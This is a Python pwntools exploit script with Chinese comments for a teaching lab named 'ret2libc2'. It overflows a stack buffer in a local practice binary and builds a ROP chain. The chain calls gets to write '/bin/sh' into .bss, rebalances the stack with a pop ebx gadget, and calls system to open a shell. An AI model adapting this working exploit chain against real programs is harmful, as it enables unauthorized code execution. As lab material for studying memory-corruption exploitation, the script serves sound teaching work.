#!/usr/bin/env python3
# 实验 2A - ret2libc2, 方案 (1): gets 写入 "/bin/sh" + pop ebx; ret 保持栈平衡
#
# 二进制里有 system 和 gets 的 PLT 表项, 但整个二进制里没有 "/bin/sh" 字符串, 所以要先用 gets
# 把 "/bin/sh" 写进一段可写内存 (.bss), 再让 system 以它为参数:
#     ret -> gets(buf2)      从.stdin 读入第二行 "/bin/sh" 写到 buf2
#         -> pop ebx; ret    gets 返回时栈上多出一个 buf2 (gets 的参数), 用 pop 弹掉, 重新对齐
#         -> system(buf2)
#
# 用法: python3 exp.py            拿到交互式 shell
#       python3 exp.py id         非交互: 在拿到的 shell 里执行命令后退出 (./run.sh all 用它做自动验证)
import sys
from pwn import *

context(os='linux', arch='i386')

elf = ELF('./ret2libc2')

gets_plt = elf.plt['gets']
system_plt = elf.plt['system']
pop_ebx_ret_addr = ROP(elf).find_gadget(['pop ebx', 'ret'])[0]    # ROPgadget --binary ret2libc2 --only 'pop|ret' | grep ebx
buf2_addr = elf.bss(0x20)                    # 任意可写地址即可, 取 .bss 里避开开头 stdin/stdout 指针的地方
log.info('gets@plt = %#x, system@plt = %#x, pop ebx ; ret = %#x, buf2 = %#x',
         gets_plt, system_plt, pop_ebx_ret_addr, buf2_addr)

# 从 s 首地址到 main() 返回地址的距离 = ebp - s + 4, 由 tools/find_offset.py 量得
offset = 0x6c + 4

payload = flat([b'a' * offset, \
                gets_plt, \
                pop_ebx_ret_addr, buf2_addr, \
                system_plt, 0xdeadbeef, buf2_addr])

sh = process('./ret2libc2')
sh.sendline(payload)
sh.sendline(b'/bin/sh')                      # 被 gets(buf2) 读走

if len(sys.argv) > 1:                       # 非交互: 拿到 shell 后执行给定命令, 供 ./run.sh all 自动验证
    try:
        sh.recvrepeat(0.3)                   # 先等目标程序把第一行读走, 否则命令会被它提前读进自己的 stdio 缓冲区
        sh.sendline(' '.join(sys.argv[1:]).encode())
        print(sh.recvrepeat(1).decode(errors='replace'), end='')
    except (EOFError, OSError):             # 进程已经崩溃, 说明没有拿到 shell
        sys.exit('[!] exploit failed: process died')
    sh.close()
else:
    sh.interactive()
